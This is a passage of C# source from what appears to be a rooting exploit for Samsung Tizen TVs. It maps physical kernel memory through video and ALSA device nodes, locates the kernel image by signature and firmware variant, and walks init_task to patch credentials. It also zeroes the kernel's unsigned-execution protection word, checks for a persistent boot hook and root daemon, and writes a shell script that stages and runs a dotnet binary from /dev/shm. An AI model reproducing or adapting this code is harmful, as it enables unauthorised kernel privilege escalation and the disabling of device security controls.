                + ",proc_prop=" + NodePropState("/proc/device-tree/sdp_mmap/samsung,socite")
                + ",sys_prop=" + NodePropState("/sys/firmware/devicetree/base/sdp_mmap/samsung,socite");
            sb.Append("dt=").Append(dt).Append(";");
            return sb.ToString();
        }

        private static string NodePathState(string path)
        {
            int fd = Native.open(path, 0);
            if (fd < 0) return "e" + Native.Errno();
            Native.close(fd);
            return "ok";
        }

        private static string NodePropState(string path)
        {
            int fd = Native.open(path, 0);
            if (fd < 0) return "e" + Native.Errno();
            byte[] b = new byte[16];
            int n = Native.read(fd, b, b.Length);
            Native.close(fd);
            if (n < 0) return "ok:re" + Native.Errno();
            var h = new StringBuilder();
            for (int i = 0; i < n && i < 12; i++) h.Append(b[i].ToString("x2"));
            return "ok:" + n + ":" + h;
        }

        private static string SdpProbe()
        {
            string outDir = "/opt/usr/media/vprobe";
            try { Directory.CreateDirectory(outDir); } catch { }
            string path = outDir + "/sdp-probe.txt";
            var sb = new StringBuilder();
            var nodes = new List<string>();
            try { nodes.AddRange(Directory.GetFiles("/dev", "video*")); } catch { }
            nodes.Sort();
            uint[] offsets = { 0x80008000u, 0x40008000u, 0x20008000u, 0x80000000u, 0x40000000u, 0x20000000u };
            int[] lengths = { 0x1000, 0x200000, 0x1580000, 0xB00000 };
            int hits = 0, okTotal = 0;
            var vErrs = new List<string>();
            var vNodeDiag = new List<string>();
            foreach (string node in nodes)
            {
                string nn = Path.GetFileName(node);
                string vn = VideoName(nn);
                int f = Native.open(node, 2 | 0x800);
                if (f < 0)
                {
                    int en = Native.Errno();
                    sb.AppendLine(nn + " [" + vn + "] open=ERR errno=" + en);
                    string k = "o" + en + (en == 13 ? "EACCES" : en == 16 ? "EBUSY" : ""); if (!vErrs.Contains(k)) vErrs.Add(k);
                    int fro = Native.open(node, 0x800);
                    string roDiag = "open=" + en + ":roOpen=" + (fro >= 0 ? "ok" : ("e" + Native.Errno()));
                    int roOk = 0; string roErr = "";
                    if (fro >= 0)
                    {
                        foreach (uint roff in new uint[] { 0x40000000u, 0x40008000u, 0x80008000u })
                        {
                            IntPtr rp = Native.mmap64(IntPtr.Zero, (UIntPtr)0x1000, 1, 1, fro, (long)roff);
                            if (rp == new IntPtr(-1) || rp == IntPtr.Zero) { int er = Marshal.GetLastWin32Error(); if (roErr.Length == 0) roErr = "ro" + er; sb.AppendLine(nn + " RO off=0x" + roff.ToString("x8") + " ERR errno=" + er); continue; }
                            byte[] rpg = new byte[16]; try { Marshal.Copy(rp, rpg, 0, 16); } catch { }
                            Native.munmap(rp, (UIntPtr)0x1000);
                            roOk++;
                            string rw = ""; for (int i = 0; i < 16; i += 4) rw += BitConverter.ToUInt32(rpg, i).ToString("x8") + " ";
                            bool rhit = SigVariant(rpg) != null; if (rhit) hits++;
                            sb.AppendLine(nn + " RO off=0x" + roff.ToString("x8") + " OK " + rw + (rhit ? "HIT" : ""));
                            IntPtr wp = Native.mmap64(IntPtr.Zero, (UIntPtr)0x1000, 3, 2, fro, (long)roff);
                            if (wp == new IntPtr(-1) || wp == IntPtr.Zero) { int er = Marshal.GetLastWin32Error(); if (roErr.Length == 0) roErr = "pvt" + er; sb.AppendLine(nn + " PVT off=0x" + roff.ToString("x8") + " ERR errno=" + er); }
                            else
                            {
                                byte[] wpg = new byte[16]; try { Marshal.Copy(wp, wpg, 0, 16); } catch { }
                                Native.munmap(wp, (UIntPtr)0x1000);
                                roOk++;
                                string ww = ""; for (int i = 0; i < 16; i += 4) ww += BitConverter.ToUInt32(wpg, i).ToString("x8") + " ";
                                bool whit = SigVariant(wpg) != null; if (whit) hits++;
                                sb.AppendLine(nn + " PVT off=0x" + roff.ToString("x8") + " OK " + ww + (whit ? "HIT" : ""));
                            }
                        }
                        Native.close(fro);
                    }
                    vNodeDiag.Add(nn + "[" + vn + "]:" + roDiag + ":roOK=" + roOk + ":" + (roErr.Length > 0 ? roErr : "e0"));
                    continue;
                }
                int nodeOK = 0; string nodeErr = "";
                foreach (uint off in offsets)
                {
                    foreach (int len in lengths)
                    {
                        IntPtr p = Native.mmap64(IntPtr.Zero, (UIntPtr)len, 3, 1, f, (long)off);
                        if (p == new IntPtr(-1) || p == IntPtr.Zero)
                        {
                            int en = Marshal.GetLastWin32Error();
                            if (nodeErr.Length == 0) nodeErr = "m" + en;
                            string k = "m" + en; if (!vErrs.Contains(k)) vErrs.Add(k);
                            sb.AppendLine(nn + " len=0x" + len.ToString("x") + " off=0x" + off.ToString("x8") + " ERR errno=" + en);
                            continue;
                        }
                        byte[] pg = new byte[16];
                        try { Marshal.Copy(p, pg, 0, 16); } catch { }
                        Native.munmap(p, (UIntPtr)len);
                        string w = "";
                        for (int i = 0; i < 16; i += 4) w += BitConverter.ToUInt32(pg, i).ToString("x8") + " ";
                        bool hit = SigVariant(pg) != null;
                        if (hit) hits++;
                        okTotal++; nodeOK++;
                        sb.AppendLine(nn + " len=0x" + len.ToString("x") + " off=0x" + off.ToString("x8") + " OK " + w + (hit ? "HIT" : ""));
                    }
                }
                vNodeDiag.Add(nn + "[" + vn + "]:rwOpen=ok:ok=" + nodeOK + ":" + (nodeErr.Length > 0 ? nodeErr : "e0"));
                Native.close(f);
            }
            var ap = ListAlsaNodes();
            var details = new List<string>();
            foreach (string a in ap)
            {
                string lab = Path.GetFileName(a).Replace("comprC0", "");
                string rRes = "", wRes = "";
                // read-only direction, PROT_READ
                int ar = Native.open(a, 0x800);
                if (ar < 0)
                {
                    int en = Native.Errno(); rRes = "o" + en;
                    sb.AppendLine("ALSA " + Path.GetFileName(a) + " r open=ERR errno=" + en);
                }
                else
                {
                    string err = "";
                    foreach (uint aoff in new uint[] { 0x80008000u, 0x40008000u, 0x20008000u })
                    {
                        IntPtr mp = Native.mmap64(new IntPtr(0x6C300000), (UIntPtr)0x1000, 1, 1 | 0x10, ar, (long)aoff);
                        if (mp == new IntPtr(-1) || mp == IntPtr.Zero)
                        {
                            int en = Marshal.GetLastWin32Error(); string k = "m" + en; if (!err.Contains(k)) err += k + "/";
                            sb.AppendLine("ALSA " + Path.GetFileName(a) + " r off=0x" + aoff.ToString("x8") + " ERR errno=" + en);
                        }
                        else
                        {
                            byte[] pg = new byte[16]; try { Marshal.Copy(mp, pg, 0, 16); } catch { }
                            Native.munmap(mp, (UIntPtr)0x1000);
                            string w = BitConverter.ToUInt32(pg, 0).ToString("x8") + ":" + BitConverter.ToUInt32(pg, 4).ToString("x8");
                            bool hit = SigVariant(pg) != null;
                            sb.AppendLine("ALSA " + Path.GetFileName(a) + " r off=0x" + aoff.ToString("x8") + " OK " + w + (hit ? " HIT" : ""));
                            rRes = "OK:" + BitConverter.ToUInt32(pg, 0).ToString("x8") + (hit ? "H" : "");
                        }
                    }
                    if (rRes.Length == 0) rRes = err.TrimEnd('/');
                    // The private pass runs whatever the shared one said: PROT_RW|MAP_PRIVATE is the combination the
                    // finder actually uses, and on NKLS-1722.1 the shared read-only pass answers EINVAL at 0x40008000
                    // on a node whose private mapping returns the kernel image. Without this the probe reported
                    // "everything refused" on a TV where the walk had already mapped the image.
                    // Each base is paired with the relative second page used by the walk; a standalone literal
                    // here would test the wrong page for every other base.
                    {
                        string pRes = "";
                        var privatePages = new List<uint>();
                        foreach (uint abase in offsets)
                        {
                            privatePages.Add(abase);
                            privatePages.Add(WalkSecondPage(abase));
                        }
                        foreach (uint aoff in privatePages)
                        {
                            IntPtr mp = Native.mmap64(new IntPtr(0x6C300000), (UIntPtr)0x1000, 3, 0x10 | 2, ar, (long)aoff);
                            if (mp == new IntPtr(-1) || mp == IntPtr.Zero)
                            {
                                int en = Marshal.GetLastWin32Error();
                                sb.AppendLine("ALSA " + Path.GetFileName(a) + " private off=0x" + aoff.ToString("x8") + " ERR errno=" + en);
                                if (pRes.Length == 0) pRes = "m" + en;
                            }
                            else
                            {
                                byte[] pg = new byte[16]; try { Marshal.Copy(mp, pg, 0, 16); } catch { }
                                Native.munmap(mp, (UIntPtr)0x1000);
                                string w = BitConverter.ToUInt32(pg, 0).ToString("x8") + ":" + BitConverter.ToUInt32(pg, 4).ToString("x8");
                                bool hit = SigVariant(pg) != null;
                                sb.AppendLine("ALSA " + Path.GetFileName(a) + " private off=0x" + aoff.ToString("x8") + " OK " + w + (hit ? " HIT" : ""));
                                pRes = "OK:" + BitConverter.ToUInt32(pg, 0).ToString("x8") + (hit ? "H" : "");
                            }
                        }
                        if (pRes.Length > 0) rRes += ",priv" + pRes;
                    }
                    Native.close(ar);
                }
                // write direction, PROT_RW then PROT_WRITE
                int aw = Native.open(a, 0x801);
                if (aw < 0)
                {
                    int en = Native.Errno(); wRes = "o" + en;
                    sb.AppendLine("ALSA " + Path.GetFileName(a) + " w open=ERR errno=" + en);
                }
                else
                {
                    string err = "";
                    foreach (int prot in new int[] { 3, 2 })
                    {
                        foreach (uint aoff in new uint[] { 0x80008000u, 0x40008000u, 0x20008000u })
                        {
                            IntPtr mp = Native.mmap64(new IntPtr(0x6C300000), (UIntPtr)0x1000, prot, 1 | 0x10, aw, (long)aoff);
                            if (mp == new IntPtr(-1) || mp == IntPtr.Zero)
                            {
                                int en = Marshal.GetLastWin32Error(); string k = "m" + en; if (!err.Contains(k)) err += k + "/";
                                sb.AppendLine("ALSA " + Path.GetFileName(a) + " w prot=" + prot + " off=0x" + aoff.ToString("x8") + " ERR errno=" + en);
                            }
                            else
                            {
                                byte[] pg = new byte[16]; try { Marshal.Copy(mp, pg, 0, 16); } catch { }
                                Native.munmap(mp, (UIntPtr)0x1000);
                                string w = BitConverter.ToUInt32(pg, 0).ToString("x8") + ":" + BitConverter.ToUInt32(pg, 4).ToString("x8");
                                bool hit = SigVariant(pg) != null;
                                sb.AppendLine("ALSA " + Path.GetFileName(a) + " w prot=" + prot + " off=0x" + aoff.ToString("x8") + " OK " + w + (hit ? " HIT" : ""));
                                wRes = "OK" + prot + ":" + BitConverter.ToUInt32(pg, 0).ToString("x8") + (hit ? "H" : "");
                            }
                        }
                    }
                    if (wRes.Length == 0) wRes = err.TrimEnd('/');
                    Native.close(aw);
                }
                details.Add(lab + ":r" + rRes + ",w" + wRes);
            }
            string tmpPath = "/tmp/vetro-sdp-probe.txt";
            try { File.WriteAllText(tmpPath, sb.ToString()); } catch { }
            try { File.WriteAllText(path, sb.ToString()); } catch { }
            string s = "probe=sdp-probe.txt hits=" + hits + " ok=" + okTotal + " V=" + nodes.Count + "[" + string.Join("/", vErrs.ToArray()) + "] nodes=" + string.Join(",", vNodeDiag.ToArray()) + " A=" + ap.Count + " " + string.Join(" ", details.ToArray());
            if (s.Length > 3000) s = s.Substring(0, 3000) + "...";
            return s;
        }

        private static void RunR12Probe(PhysMem mem, K.Variant variant, uint delta)
        {
            string dir = Path.GetDirectoryName(typeof(Payload).Assembly.Location);
            if (string.IsNullOrEmpty(dir) || !File.Exists(Path.Combine(dir, "R12Probe.dll"))) dir = "/opt/usr/apps/org.vetro.physmap/bin";
            string outDir = "/opt/usr/media/vprobe";
            try { Directory.CreateDirectory(outDir); } catch { }
            byte[] dotnetBytes;
            try { dotnetBytes = File.ReadAllBytes(Path.Combine(dir, "dotnet1720")); }
            catch { dotnetBytes = new byte[0]; }
            if (dotnetBytes.Length > 0)
            {
                File.WriteAllBytes("/dev/shm/vetro-dotnet1720", dotnetBytes);
                Native.chmod("/dev/shm/vetro-dotnet1720", 493);
            }
            foreach (string f in new[] { "R12Probe.dll", "R12Probe.runtimeconfig.json", "R12Probe.deps.json" })
            {
                try { File.Copy(Path.Combine(dir, f), "/dev/shm/" + f, true); } catch { }
            }
            string script =
                "run5(){ n=$1; shift; \"$@\" >/tmp/r12b-$n.out 2>&1 & p=$!; i=0; while kill -0 $p 2>/dev/null && [ $i -lt 5 ]; do sleep 1; i=$((i+1)); done; if kill -0 $p 2>/dev/null; then kill -9 $p 2>/dev/null; echo \"$n rc=124\"; else wait $p; echo \"$n rc=$?\"; fi; head -c 500 /tmp/r12b-$n.out 2>/dev/null; echo; }\n" +
                "RT=/usr/share/dotnet/shared/Microsoft.NETCore.App/3.1.3\n" +
                "ALT=$(readlink -f /usr/share/dotnet.tizen/netcoreapp 2>/dev/null)\n" +
                "DLL=/dev/shm/R12Probe.dll\n" +
                "echo ENV; echo zone=$(cat /proc/self/zone 2>&1); echo label=$(cat /proc/self/attr/current 2>&1); echo cgroup=$(cat /proc/self/cgroup 2>&1 | tr '\\n' ','); echo pid1=$(cat /proc/1/comm 2>&1); echo p1root=$(readlink /proc/1/root 2>&1); echo cgmnts=$(grep cgroup /proc/self/mountinfo 2>/dev/null | head -5 | tr '\\n' ';'); echo appdir=" + dir + "\n" +
                "echo LS; ls -ld \"$RT\" \"$ALT\" /dev/shm/vetro-dotnet1720 /dev/shm/R12Probe.dll /opt/usr/apps/org.vetro.physmap/bin 2>&1; ls -l /opt/usr/apps/org.vetro.physmap/bin 2>&1 | head -10\n" +
                "echo D1720_A; rm -f /opt/usr/media/vprobe/r12b-marker-a.txt; run5 d1720a /dev/shm/vetro-dotnet1720 --clr-path \"$RT\" \"$DLL\" --marker /opt/usr/media/vprobe/r12b-marker-a.txt; echo marker=$(cat /opt/usr/media/vprobe/r12b-marker-a.txt 2>&1)\n" +
                "echo D1720_B; rm -f /opt/usr/media/vprobe/r12b-marker-b.txt; run5 d1720b /dev/shm/vetro-dotnet1720 \"$DLL\" --clr-path \"$RT\" --marker /opt/usr/media/vprobe/r12b-marker-b.txt; echo marker=$(cat /opt/usr/media/vprobe/r12b-marker-b.txt 2>&1)\n" +
                "echo D1720_ALT; rm -f /opt/usr/media/vprobe/r12b-marker-c.txt; run5 d1720c /dev/shm/vetro-dotnet1720 --clr-path \"$ALT\" \"$DLL\" --marker /opt/usr/media/vprobe/r12b-marker-c.txt; echo marker=$(cat /opt/usr/media/vprobe/r12b-marker-c.txt 2>&1)\n" +
                "echo LAUNCHER; rm -f /opt/usr/media/vprobe/r12b-marker-l.txt; run5 launcher /usr/bin/dotnet-launcher --standalone \"$DLL\" --marker /opt/usr/media/vprobe/r12b-marker-l.txt; echo marker=$(cat /opt/usr/media/vprobe/r12b-marker-l.txt 2>&1)\n";
            string sh = outDir + "/r12b-probe.sh";
            File.WriteAllText(sh, script, new UTF8Encoding(false));
            ShellProbe(sh, outDir + "/r12b-probe.txt");
        }

        // s_uepStatus is one kernel data word in the same window as the cred patch: 1 blocks unsigned
        // helpers (the dock host, Shards), 0 lets them run. Written through K.Phys and read back through a
        // fresh mapping, because a private map would otherwise read its own copy and call the write done.
        // Never throws: a refusal here is no worse than leaving UEP armed, and root is already ours.
        internal static string DisarmUep(PhysMem mem, K.Variant variant, uint delta)
        {
            if (variant == null || variant.Uep == 0u) return "UEP=SKIP (no address for this variant)";
            try
            {
                uint phys = K.Phys(variant.Uep, delta);
                uint before = mem.Read32(phys);
                if (before == 0u) return "UEP=ALREADY-OFF";
                mem.WriteBytes(phys, new byte[4], 4);
                mem.FlushMap();
                uint after = mem.Read32(phys);
                if (after == 0u) return "UEP=OFF (0x" + before.ToString("x8") + " -> 0)";
                return "UEP=FAIL (still 0x" + after.ToString("x8") + ")";
            }
            catch (Exception e) { return "UEP=FAIL " + e.GetType().Name; }
        }

        internal static string Run()
        {
            bool restore = false;
#if RESTORE
            restore = true;
#endif
            uint myUid = Native.getuid(), myGid = Native.getgid(), myEuid = Native.geteuid(), myEgid = Native.getegid();
            uint myPid = (uint)Native.getpid();
            string myComm = ReadSelfComm();
            string bootMark = Persist.ReadBootMark();
            var S = new List<string>();
            ProbeHint = "";
            S.Add("VPPP " + BuildVersion + " " + (restore ? "RESTORE" : "PERSIST") + " uid=" + myUid + " gid=" + myGid + " euid=" + myEuid + " pid=" + myPid + " comm=" + myComm);
            string fwDetails = ReadFirmwareDetails();
            string kernelVer = ReadKernelVersion();
            string kernelShort = kernelVer;
            Match km = Regex.Match(kernelVer, @"version ([0-9][^ ]*)");
            Match kb = Regex.Match(kernelVer, @"(#1 .*)$");
            if (km.Success && kb.Success) kernelShort = km.Groups[1].Value + " " + kb.Groups[1].Value;
            S.Add("BOOTMARK=" + bootMark);
            S.Add(fwDetails);
            S.Add("KERNEL=" + kernelShort);
            S.Add("NOW=" + DateTime.Now.ToString("HH:mm:ss") + " PREV_AGENT=" + ReadSmall("/opt/usr/media/vprobe/root-agent-status.txt", 250) + " LAUNCHLOG=" + ReadSmall("/tmp/vetro-agent-launch.log", 110));
            Say("VPP=" + BuildVersion + " CGROUP=" + ReadSmall("/opt/usr/media/vprobe/root-agent-cgroup.txt", 190));
            Say("persist app start restore=" + restore + " uid=" + myUid + " gid=" + myGid + " pid=" + myPid + " comm=" + myComm);
            CrashBreadcrumb("run " + (restore ? "restore" : "persist") + " " + myComm + " pid=" + myPid + " boot=" + bootMark);
            Say("bootmark: " + bootMark + " " + fwDetails + " kernel=" + kernelVer);
            string fwVer = ReadPrdInfoValue("Version");
            if (!restore && fwVer.Length > 0 && !FirmwareSupported(fwVer))
            {
                S.Add("RESULT UNSUPPORTED-FIRMWARE " + fwVer);
                ScreenText = string.Join(" | ", S.ToArray());
                Say("unsupported firmware: " + fwVer);
                return Log.ToString();
            }
            if (!restore)
            {
                string hookInfo;
                if (Persist.BootHookActive(out hookInfo))
                {
                    if (Persist.LiveRootDaemon())
                    {
                        S.Add("RESULT ROOT=BOOT-HOOK " + hookInfo);
                        Say("RESULT ROOT=BOOT-HOOK " + hookInfo); Say("ROOT_SOURCE=BOOT-HOOK");
                        PhysProbeOnce(S);
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    S.Add("HOOK-MARKER-NO-AGENT");
                    Say("hook marker active but no live root daemon; continuing normal root path (old hook or missing hook daemon copy)");
                }
                string existingInfo;
                if (ExistingRootAgent(out existingInfo))
                {
                    S.Add("RESULT ROOT=ALREADY " + existingInfo);
                    ScreenText = string.Join(" | ", S.ToArray());
                    Say("RESULT ROOT=ALREADY " + existingInfo); Say("ROOT_SOURCE=EXISTING");
                    return Log.ToString();
                }
            }

            string memMB = "?";
            try
            {
                foreach (string l in File.ReadAllLines("/proc/meminfo"))
                    if (l.StartsWith("MemTotal:"))
                    {
                        string[] p = l.Split(new char[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                        if (p.Length >= 2) memMB = (int.Parse(p[1]) / 1024) + "MB";
                        break;
                    }
            }
            catch { }
            string boot = "";
            foreach (string bp in new[] { "/proc/device-tree/chosen/bootargs", "/sys/firmware/devicetree/base/chosen/bootargs", "/proc/cmdline" })
            {
                try { if (boot.Length == 0 && File.Exists(bp)) boot = File.ReadAllText(bp); } catch { }
            }
            boot = boot.TrimEnd('\0', '\n', '\r', ' ', '\t');
            var ranges = new List<MemRange>(); uint firstRam = 0;
            bool haveMem = ParseMemTokens(boot, ranges, out firstRam);
            if (!haveMem) haveMem = ReadDtbMemory(ranges, out firstRam);
            var memDiag = new StringBuilder();
            foreach (var r in ranges) { if (memDiag.Length > 0) memDiag.Append(","); memDiag.Append("0x").Append(r.s.ToString("x8")).Append("-0x").Append(r.e.ToString("x8")); }
            Say("MEM=" + (haveMem ? (memDiag.Length > 0 ? memDiag.ToString() : "true") : "none") + " boot=" + (boot.Length > 0 ? boot.Substring(0, Math.Min(boot.Length, 160)) : "none"));

            var nodes = new List<string>();
            try { nodes.AddRange(Directory.GetFiles("/dev", "video*")); } catch { }
            nodes.Sort();
            nodes.AddRange(ExtraNodes());
            var cands = new List<uint>();
            if (haveMem) foreach (var r in ranges) { cands.Add(r.s & 0xfffff000u); uint c8 = (r.s + 0x8000u) & 0xfffff000u; if (!cands.Contains(c8)) cands.Add(c8); }
            foreach (uint c in new uint[] { 0x03008000u, 0x02008000u, 0x04008000u, 0x40000000u, 0x40008000u, 0x20008000u, 0x80008000u })
                if (!cands.Contains(c)) cands.Add(c);

            int fd = -1; string workNode = ""; uint basePhys = 0; K.Variant variant = null;
            bool isAlsa = false; bool privateMap = false;
            MapStrategy mapMode = new MapStrategy("anon-shared", 0, PROT_RW, MAP_SHARED, false, null);
            var nodeDiag = new StringBuilder();
            nodeDiag.Append("NODES=" + nodes.Count);
            foreach (string node in nodes)
            {
                int[] modes = new int[] { O_RDWR | O_NONBLOCK | O_CLOEXEC, O_NONBLOCK | O_CLOEXEC };
                foreach (int openMode in modes)
                {
                    bool ro = (openMode & O_RDWR) == 0;
                    int f = Native.open(node, openMode);
                    if (f < 0) { nodeDiag.Append(" ").Append(Path.GetFileName(node)).Append("[").Append(VideoName(Path.GetFileName(node))).Append("]").Append(ro ? ":ro" : ":rw").Append("o").Append(Native.Errno()); continue; }
                    bool foundHere = false;
                    foreach (uint c in cands)
                    {
                        if (haveMem)
                        {
                            bool inRam = false;
                            foreach (var r in ranges) if (c >= r.s && c + 0x1000 <= r.e) { inRam = true; break; }
                            if (!inRam) continue;
                        }
                        IntPtr p = Native.mmap64(IntPtr.Zero, (UIntPtr)0x1000, PROT_RW, ro ? 2 : MAP_SHARED, f, (long)(c & 0xfffff000u));
                        if (p == new IntPtr(-1) || p == IntPtr.Zero)
                        {
                            if (ProbeHint.Length < 900 && (c == 0x40000000u || c == 0x40008000u || c == 0x80008000u))
                                ProbeHint += Path.GetFileName(node) + (ro ? ":priv" : ":mmap") + "0x" + c.ToString("x8") + ":e" + Native.Errno() + ";";
                            continue;
                        }
                        byte[] pg = new byte[16];
                        try { Marshal.Copy(p, pg, 0, 16); } catch { pg = new byte[16]; }
                        Native.munmap(p, (UIntPtr)0x1000);
                        var sv = SigVariant(pg);
                        if (sv == null && ProbeHint.Length < 700 && (c == 0x20008000u || c == 0x80008000u || c == 0x40008000u || c == 0x04008000u || c == 0x03008000u))
                            ProbeHint += Path.GetFileName(node) + (ro ? ":priv" : "") + ":0x" + c.ToString("x8") + "=" + BitConverter.ToUInt32(pg, 0).ToString("x8") + "," + BitConverter.ToUInt32(pg, 4).ToString("x8") + "," + BitConverter.ToUInt32(pg, 8).ToString("x8") + ";";
                        if (sv != null) { basePhys = c; variant = sv; foundHere = true; privateMap = ro; break; }
                    }
                    if (foundHere) { fd = f; workNode = node; nodeDiag.Append(" ").Append(Path.GetFileName(node)).Append("[").Append(VideoName(Path.GetFileName(node))).Append("]").Append(ro ? ":priv=hit" : ":rw=hit"); break; }
                    Native.close(f);
                }
                if (fd >= 0) break;
            }
            Say(nodeDiag.ToString());
            if (fd < 0)
            {
                int alsaTries = 0;
                for (int attempt = 0; attempt < 12 && fd < 0; attempt++)
                {
                    try { if (FindAlsa(ranges, haveMem, cands, out workNode, out fd, out basePhys, out variant, out mapMode)) isAlsa = true; } catch { }
                    alsaTries++;
                    if (fd < 0 && attempt < 11)
                    {
                        ScreenText = string.Join(" | ", S.ToArray()) + " | alsa-retry=" + alsaTries;
                        Thread.Sleep(1000);
                    }
                }
                if (alsaTries > 1) S.Add("alsaTries=" + alsaTries);
            }
            if (fd < 0)
            {
                try
                {
                    string sn; int sf; uint sb; K.Variant sv; MapStrategy sm;
                    if (FindSdpMem(ranges, haveMem, cands, out sn, out sf, out sb, out sv, out sm))
                    {
                        workNode = sn; fd = sf; basePhys = sb; variant = sv; isAlsa = true; mapMode = sm;
                        S.Add("SDP_MEM=hit");
                    }
                }
                catch { }
            }
            if (fd < 0)
            {
                AuxProbes(S);
                S.Add("RESULT NO-KERNEL-BASE");
                ScreenText = string.Join(" | ", S.ToArray());
                if (ProbeHint.Length > 0) Say("probe " + ProbeHint);
                // The matrix matters most when nothing was found: that is the NKLS-1722.1 case and the
                // reason the strategies exist, so it cannot sit behind an early return.
                Say("map=" + (AlsaDiag.Length > 0 ? AlsaDiag : SdpDiag));
                Say("alsaMap=" + string.Join(",", AlsaMapAddrs().ConvertAll(x => "0x" + x.ToString("x")).ToArray()));
                Say("no kernel base");
                return Log.ToString();
            }
            uint delta = K.KIMG_VIRT - basePhys;
            VariantName = variant.Name;
            bool ptmlMonitor = variant.Name == "PTML-1740.0" && Regex.IsMatch(fwVer, @"^T-PTMLWWC-1740\.", RegexOptions.IgnoreCase);
            // T-PTMLDEUC-1722.0 shares the Image head with PTML-1740.0, so SigVariant picks the 1740.0 entry and this
            // used to rename it "PTML-1722.0" - a variant that was never derived, on a Q70B whose walk then read
            // "systemd" where init_task's comm belongs and ended ROOT=NO (2026-12-21). The constants stay what they
            // are; the name now says so, so a report cannot be read as if the 1722.0 constants existed.
            if (variant.Name == "PTML-1740.0" && !ptmlMonitor)
                variant = new K.Variant("PTML-1722.0+1740consts", variant.S0, variant.S1, variant.S2, variant.S3, variant.InitTask, variant.InitCred, variant.Uep);
            VariantName = variant.Name;
            if (!isAlsa) mapMode = new MapStrategy(privateMap ? "anon-priv" : "anon-shared", 0, PROT_RW, privateMap ? 2 : MAP_SHARED, false, null);
            S.Add("node=" + Path.GetFileName(workNode) + " img=" + variant.Name + " base=0x" + basePhys.ToString("x8") + " mode=" + mapMode.Name + " delta=0x" + delta.ToString("x8"));
            if (isAlsa)
            {
                string mapDiag = AlsaDiag.Length > 0 ? AlsaDiag : SdpDiag;
                Say("map=" + mapDiag);
                if (mapDiag.IndexOf("one page only", StringComparison.Ordinal) >= 0)
                    S.Add("map=one page only - the node refuses the page the walk needs");
            }
            if (isAlsa && mapMode.Prot == 1)
            {
                S.Add("RESULT NO-WRITE alsa read-only mapping only");
                ScreenText = string.Join(" | ", S.ToArray());
                return Log.ToString();
            }
            Say("node=" + workNode + " img=" + variant.Name + " base=0x" + basePhys.ToString("x8") + " delta=0x" + delta.ToString("x8"));

            try
            {
                using (PhysMem mem = new PhysMem(fd, mapMode))
                {
                    K.ResetSparsemem();
                    if (variant.Dynamic)
                    {
                        uint dynTask, dynCred, dynMod, dynTasks, dynRealCred, dynCredOff, dynCommOff, dynPidOff; string dynDiag;
                        if (!DiscoverDynamic(mem, basePhys, delta, out dynTask, out dynCred, out dynMod, out dynTasks, out dynRealCred, out dynCredOff, out dynCommOff, out dynPidOff, out dynDiag))
                        {
                            S.Add("RESULT NO-WRITE " + dynDiag);
                            ScreenText = string.Join(" | ", S.ToArray());
                            Say(dynDiag);
                            return Log.ToString();
                        }
                        variant = new K.Variant("DYN-1722.0", variant.S0, variant.S1, variant.S2, variant.S3, dynTask, dynCred, 0) { TasksOff = dynTasks, PidOff = dynPidOff, RealCredOff = dynRealCred, CredOff = dynCredOff, CommOff = dynCommOff };
                        K.ModprobeVA = dynMod;
                        VariantName = variant.Name;
                        S.Add("DYN " + dynDiag);
                        Say("DYN " + dynDiag);
                    }
                    if (variant.Modprobe != 0u) K.ModprobeVA = variant.Modprobe;
                    if (variant.FlagVA == 0u && fwVer.StartsWith("T-NKL", StringComparison.OrdinalIgnoreCase) && kernelVer.Contains("5.4.77"))
                    { variant.FlagVA = 0xC08A6EDCu; variant.Va2PaVA = 0xC08C5224u; }
                    if (variant.FlagVA != 0u && variant.Va2PaVA != 0u) K.InitSparsemem(mem, delta, variant.FlagVA, variant.Va2PaVA);
                    if (K.Va2Pa == null)
                    {
                        string autoDiag;
                        if (K.InitSparsememAuto(mem, basePhys, delta, variant.InitTask, out autoDiag)) { S.Add(autoDiag); Say("SPARSE " + autoDiag); }
                    }
                    uint initPhys = K.Phys(variant.InitTask, delta);
                    if (!InsideRam(ranges, haveMem, initPhys, 0x400))
                    {
                        S.Add("RESULT NO-WRITE init_task outside declared RAM");
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    string initComm = ReadComm(mem, initPhys + variant.CommOff);
                    uint initPid = mem.Read32(initPhys + variant.PidOff);
                    string uepText = variant.Uep != 0 ? ("0x" + mem.Read32(K.Phys(variant.Uep, delta)).ToString("x8")) : "na";
                    S.Add("init_task comm=" + initComm + " pid=" + initPid + " uep=" + uepText);
                    if (initPid != 0u || !initComm.StartsWith("swapper"))
                    {
                        S.Add("RESULT NO-WRITE init_task sanity failed");
                        ScreenText = string.Join(" | ", S.ToArray());
                        return Log.ToString();
                    }
                    // PTMU-1722.1 runs Samsung sdp_sparsemem: allocatable RAM regions are mapped
                    // consecutively in VA (4 MB chunks) and __pa uses VA2PA_TBL (conv_A). K.Phys
                    // uses the live table for PTMU-1722.1; KSU2E-1722.0 stays linear delta.
                    // Evidence: PTMU-1722.1 firmware analysis and QEMU validation.
                    uint headVirt = variant.InitTask + variant.TasksOff;
                    uint sig15c = mem.Read32(initPhys + 0x15c);
                    uint tNext = mem.Read32(initPhys + variant.TasksOff);
                    uint tPrev = mem.Read32(initPhys + variant.TasksOff + 4);
                    bool nextLow = K.IsLowmem(tNext) && (tNext & 3u) == 0;
                    bool prevLow = K.IsLowmem(tPrev) && (tPrev & 3u) == 0;
                    bool readCheck = (sig15c == 0xC09605C0u) && initComm == "swapper/0" && nextLow && prevLow;
                    string nextPhysText = "na";
                    string hopPhysText = "na";
                    string naiveText = "na";
                    uint hopIdx = 0u, hopBase = 0u;
                    if (nextLow)
                    {
                        uint nv = tNext - variant.TasksOff;
                        uint np = K.Phys(nv, delta);
                        nextPhysText = "0x" + np.ToString("x8");
                        hopPhysText = "0x" + K.Phys(tNext, delta).ToString("x8");
                        naiveText = "0x" + (nv - delta).ToString("x8");
                        hopIdx = (nv - K.PAGE_OFFSET) >> 22;
                        if (K.Va2Pa != null && hopIdx < (uint)K.Va2Pa.Length) hopBase = K.Va2Pa[hopIdx];
                    }
                    string spDiag = "SPARSE=" + K.SparsememMode + " flag=0x" + K.SparsememFlag.ToString("x8");
                    if (K.Va2Pa != null)
                    {
                        spDiag += " E=" + K.Va2Pa.Length + " t0=0x" + K.Va2Pa[0].ToString("x8");
                        if (K.Va2Pa.Length > 128) spDiag += " t128=0x" + K.Va2Pa[128].ToString("x8");
                        spDiag += " hopIdx=" + hopIdx + " hopBase=0x" + hopBase.ToString("x8");
                    }
                    Say(spDiag);
